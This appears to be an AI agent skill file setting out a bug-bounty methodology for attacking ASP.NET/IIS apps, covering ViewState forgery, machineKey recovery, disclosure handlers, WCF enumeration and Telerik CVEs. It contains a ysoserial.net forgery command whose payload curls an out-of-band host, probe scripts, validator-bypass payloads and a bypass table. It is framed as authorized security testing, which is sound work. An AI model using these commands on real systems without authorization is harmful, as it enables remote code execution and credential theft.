---
name: hunt-aspnet
description: 'Hunts ASP.NET / IIS-specific vulnerabilities on Windows web apps — classic Webforms,
  WCF, and SharePoint farms. Covers __VIEWSTATE deserialization (signed-only vs encrypted —
  __VIEWSTATEENCRYPTED="" means signature-only and forgeable once the machineKey leaks →
  ysoserial.net TypeConfuseDelegate → RCE in w3wp.exe), machineKey recovery (web.config
  disclosure, source/GitHub leak, AutoGenerate farm fingerprinting), the dual-parser
  MAC-before-parse anti-pattern (ObjectStateFormatter vs LosFormatter differential), padding-oracle
  / request-validator bypass, trace.axd and elmah.axd anonymous disclosure (live tokens, connection
  strings, stack traces), customErrors mode=Off leaks, WCF .svc/?wsdl/?mex enumeration, Telerik UI
  WebResource.axd RCE (CVE-2017-11317 RAU upload, CVE-2019-18935 deserialization), and SafeControl
  reflection enumeration. Use when the target sends X-AspNet-Version / Microsoft-IIS, sets
  ASP.NET_SessionId/.ASPXAUTH, or shows __VIEWSTATE in form bodies, to test ViewState forgery,
  handler disclosure, or Telerik RCE. Activates for __VIEWSTATE, machineKey, ysoserial.net,
  trace.axd, elmah.axd, .svc?wsdl, Telerik WebResource.axd, and ViewState MAC.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- aspnet
- iis
- viewstate
- deserialization
- machinekey
- telerik
- sharepoint
- information-disclosure
- bug-bounty
- ATT&CK-T1190
- OWASP-A05
- OWASP-A08
- CWE-502
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1505.003
owasp:
- A05:2021-Security-Misconfiguration
- A08:2021-Software-and-Data-Integrity-Failures
related_skills:
- hunt-rce
- hunt-deserialization
- source-leak-hunt
- hunt-file-upload
---
# Hunt: ASP.NET / IIS

## When to Use

Use this skill when the target is a classic ASP.NET app on IIS — Webforms, WCF, or SharePoint.
Fingerprints: `X-AspNet-Version`, `Server: Microsoft-IIS`, `ASP.NET_SessionId`/`.ASPXAUTH`
cookies, and `__VIEWSTATE` hidden fields in form bodies (`__VIEWSTATE` = Webforms, not MVC/Razor/
Blazor). The headline bug class is **ViewState deserialization**: signature-only ViewState plus a
recovered `machineKey` is RCE every time; even patched systems yield disclosure-tier findings.

Highest-value targets:

- **SharePoint farms** (2013/2016/2019/SE) — signed-only ViewState + permissive ToolPane.aspx +
  anonymous FormDigest (CVE-2025-53770 "ToolShell" precondition chain).
- **Telerik UI for ASP.NET AJAX** — `Telerik.Web.UI.WebResource.axd` RCE (CVE-2017-11317 RAU
  upload; CVE-2019-18935 deserialization with keys).
- **Classic Webforms enterprise apps** — banking/HR/dealer portals on .NET Framework 4.x.
- **WCF `.svc` admin services**, **Sitecore/DNN/Umbraco** ViewState paths.

**Authorization:** only test targets covered by an explicit, written engagement scope. ViewState
forgery executes code in the IIS worker and disclosure handlers can dump live PII/tokens — prefer
read-only fingerprinting first, never exfiltrate beyond what scope permits, and treat a recovered
machineKey as a live secret (never log or retain it).

## Prerequisites

- `curl` + `python3`/`requests` for ViewState probes; `xmllint` for WSDL.
- `ysoserial.net` (and `viewgen`) for ViewState forgery once a machineKey is recovered.
- The page's `__VIEWSTATE`/`__VIEWSTATEGENERATOR` values and the `__VIEWSTATEENCRYPTED` state.
- For Telerik: the component version (from JS bundle metadata) to map the right CVE.

## The Proof Gate (read first — non-negotiable)

A disclosed handler or a present primitive is **not** the impact. ViewState being signed-only is a
primitive; `trace.axd` returning 200 is only Critical if it actually leaks live secrets. Assert
severity by **what is reachable**, not by what is exposed.

**NOT confirmation:**
- `__VIEWSTATEENCRYPTED=""` with no recovered key — a primitive, Low/Medium, not RCE.
- A 500 stack trace with no credentials/connection strings — usually Low.
- A `.svc?wsdl` listing — surface enumeration, not access to a protected operation.

**IS confirmation:**
- A forged ViewState (valid MAC via recovered key) executes a command — OOB callback or output
  in `w3wp.exe` context.
- `trace.axd`/`elmah.axd` returns **live** `Authorization: Bearer …` headers, session cookies, or
  a DB connection string to an anonymous request.
- A Telerik upload/deserialization yields a written `.aspx` that executes, or RCE output.

**Workflow:** fingerprint → identify the primitive (signed-only ViewState, exposed handler,
Telerik) → recover the key or the live secret → claim Critical only when the chain ends in RCE or
real credential/PII exposure. A bare primitive is reported at primitive severity.

## Workflow

### Step 1 — Fingerprint framework + version
```bash
curl -sI "https://$TARGET/" | grep -iE "x-aspnet-version|x-powered-by|server: microsoft-iis|asp.net_sessionid"
# Trigger a 500 (stale ViewState) to leak the exact patch level
curl -sk -X POST "https://$TARGET/page.aspx" --data "__VIEWSTATE=AAAA&__VIEWSTATEGENERATOR=AAAA" \
  | grep -iE "Validation of viewstate|state information is invalid|Microsoft .NET Framework Version"
```

### Step 2 — Locate ViewState and check encryption
Spider for `name="__VIEWSTATE"`. Read `__VIEWSTATEENCRYPTED`: empty (`value=""`) = signature-only
(recover `validationKey` alone to forge); non-empty = signed **and** encrypted (need both keys).

### Step 3 — Dual-parser MAC-bypass differential
Send 7 ViewState shapes and classify the error; two distinct messages prove two parser entry
points, one dispatching before the MAC check on some shapes:
```python
import requests, re
S = requests.Session(); S.verify = False
r = S.get("https://target.example/path/page.aspx")
vsg = re.search(r'__VIEWSTATEGENERATOR" id="__VIEWSTATEGENERATOR" value="([^"]+)', r.text).group(1)
real = re.search(r'__VIEWSTATE" id="__VIEWSTATE" value="([^"]+)', r.text).group(1)
for label, vs in [("trivial","AAAA"), ("real",real), ("flipped",real[:50]+"X"+real[51:]),
                  ("oversize","A"*100000), ("xml-shaped","<xss/>"),
                  ("losformatter","/wEPDwUKMTcxNzgyOTQwMmRk"+"A"*40)]:
    rr = S.post("https://target.example/path/page.aspx",
                data={"__VIEWSTATE":vs, "__VIEWSTATEGENERATOR":vsg})
    t = re.search(r'<title>([^<]+)</title>', rr.text)
    print(f"  [{label:12s}] {rr.status_code}  {t.group(1)[:80] if t else '-'}")
# "Validation of viewstate MAC failed" vs "state information is invalid" = dual-parser differential
```

### Step 4 — Forge ViewState once a machineKey is recovered
Recover the key from web.config disclosure, `elmah.axd`, a source/GitHub leak, or Telerik's
baked-in keys, then:
```bash
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "curl https://OOB/vs-rce" \
  --generator="$VSGENERATOR" --validationkey="$VK" --validationalg="SHA1"   # add --decryptionkey if encrypted
# POST the forged __VIEWSTATE; watch OOB for the callback (RCE in w3wp.exe)
```

### Step 5 — Disclosure handlers
```bash
curl -sk -o /dev/null -w "%{http_code}\n" "https://$TARGET/trace.axd"   # 200 = full request dump
curl -sk -o /dev/null -w "%{http_code}\n" "https://$TARGET/elmah.axd"   # 200 = error log + stack traces
# If localhost-only, retry with: -H "X-Forwarded-For: 127.0.0.1"
```

### Step 6 — WCF service enumeration
```bash
curl -sk "https://$TARGET/" -o body.html; grep -oE '/[a-zA-Z0-9/_-]+\.svc' body.html | sort -u
curl -sk "https://$TARGET/Service.svc?wsdl" | xmllint --format - | head -60
curl -sk "https://$TARGET/Service.svc/mex"   # metadata exchange — may list admin ops
```

### Step 7 — Request-validator bypass
```
# Default blocks < in querystring; contexts the validator doesn't reach:
?q=javascript:alert(1)              # no < at all
Cookie: foo=<script>               # cookie body not validated
Referer: http://x/<script>         # referer not validated (classic ASP.NET)
# JSON/XML/multipart bodies — different content-type, validator not applied
```

### Step 8 — Telerik
```bash
curl -sk -X POST "https://$TARGET/Telerik.Web.UI.WebResource.axd?type=rau"
# RadAsyncUploadHandler response = Telerik present. Map by version:
#   <= 2017.1.118  -> CVE-2017-11317 RAU upload->RCE (keys baked into public DLL)
#   2017Q3-2019Q3  -> CVE-2019-18935 deserialization (needs leaked machineKey + telerikEncryptionKey)
```

### Step 9 — Chain
Signed-only ViewState + recovered machineKey → ysoserial.net → RCE. elmah.axd connection string →
DB. Telerik version → CVE → webshell. Document the chain end-to-end with OOB/credential evidence.

## Payload / Bypass Reference

| Defense | Bypass |
|---------|--------|
| `__VIEWSTATEENCRYPTED` non-empty | recover both decryption + validation keys (source/config leak) — else not triggerable |
| `EnableViewStateMac=true` | recover `validationKey` from web.config / AutoGenerate fingerprint; ysoserial.net legacy mode |
| Request validator blocks `<` | move payload to Cookie / Referer / JSON / multipart filename |
| `trace.axd` localhost-only | `X-Forwarded-For: 127.0.0.1` if it trusts Forwarded-For |
| WCF `.svc` 401 anon | try `?wsdl` / `?mex` first — metadata often anonymously enumerable |
| Telerik upload patched | check version: pre-2017Q1 = RAU RCE; 2017Q3-2019Q3 = CVE-2019-18935 |
| `customErrors mode="On"` | force a parser-level exception (bad Content-Length, malformed ViewState) below the handler |

Real grounding: CVE-2017-11317 / CVE-2019-18935 (Telerik), CVE-2025-53770 (SharePoint ToolShell),
CVE-2021-42237 (Sitecore), CVE-2019-0604 (SharePoint SafeControl family).

## Validation Gate (before reporting)

Confirm all three — the grounding gate that separates impact from an exposed handler:

1. **What can the attacker do now?** RCE via a forged ViewState (OOB callback in `w3wp.exe`), live
   tokens/connection strings dumped by trace.axd/elmah.axd, or a Telerik webshell — not a
   signed-only-ViewState primitive without a key, not a bare stack trace.
2. **What does the victim lose?** Full server RCE (Critical), live credentials/PII to anonymous
   internet (Critical/High), or internal topology (Low/Medium). A primitive with no chain is
   primitive severity — grade honestly.
3. **Reproducible in 10 minutes from scratch?** Copy-pasteable curl/Python per step; for RCE
   chains, link the exact tool (ysoserial.net/viewgen) and gadget, and a second person reproduces it.

## Key Concepts

| Term | Definition |
|------|-----------|
| **ViewState** | Webforms state in `__VIEWSTATE`; deserialized server-side — forgeable if MAC/encryption is bypassable |
| **__VIEWSTATEENCRYPTED** | Empty = signed-only (validationKey alone forges); non-empty = also encrypted |
| **machineKey** | The `<machineKey>` validation/decryption keys; recovery → ViewState forgery → RCE |
| **Dual-parser anti-pattern** | ObjectStateFormatter vs LosFormatter deserialize in different order vs the MAC check |
| **trace.axd / elmah.axd** | Trace/error-log handlers; anonymous access can leak live tokens and connection strings |

## Tools & Systems

- **ysoserial.net / viewgen** — ViewState forgery once a machineKey is recovered
- **curl + python/requests** — fingerprinting, the dual-parser differential, handler probes
- **xmllint** — format `.svc?wsdl` / `?mex` output for WCF enumeration
- **source-leak recon** — find `<machineKey>` in web.config disclosures and GitHub leaks

## Common Pitfalls

- **Calling a primitive Critical.** Signed-only ViewState without a recovered key is Low/Medium —
  RCE needs the key.
- **Over-rating stack traces.** A verbose 500 is Low unless it carries credentials/connection
  strings — read the body.
- **Treating a WSDL listing as access.** Metadata enumeration ≠ reaching a protected operation.
- **Ignoring Telerik version.** The CVE (and whether you need keys) depends entirely on the build —
  fingerprint it.
- **Mishandling a recovered machineKey.** It is a live secret — confirm impact minimally, never
  retain it.

## Related Skills & Chains

- **hunt-rce** — ViewState deserialization is the headline ASP.NET RCE path; signed-only ViewState +
  leaked machineKey → ysoserial.net `TypeConfuseDelegate` → command in the worker process.
- **hunt-deserialization** — ViewState, Telerik, and Sitecore paths are .NET deserialization
  instances; the gadget-chain discipline is shared.
- **source-leak-hunt** — web.config disclosure and GitHub leaks are the primary source of the
  `<machineKey>` that makes ViewState forgeable.
- **hunt-file-upload** — Telerik RadAsyncUpload (and DNN/Umbraco/Kentico handlers) are upload→RCE;
  a written `.aspx` in a web-served path runs under the app-pool identity.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public disclosures and
authorized engagement experience; see the source repo for the original citations.*
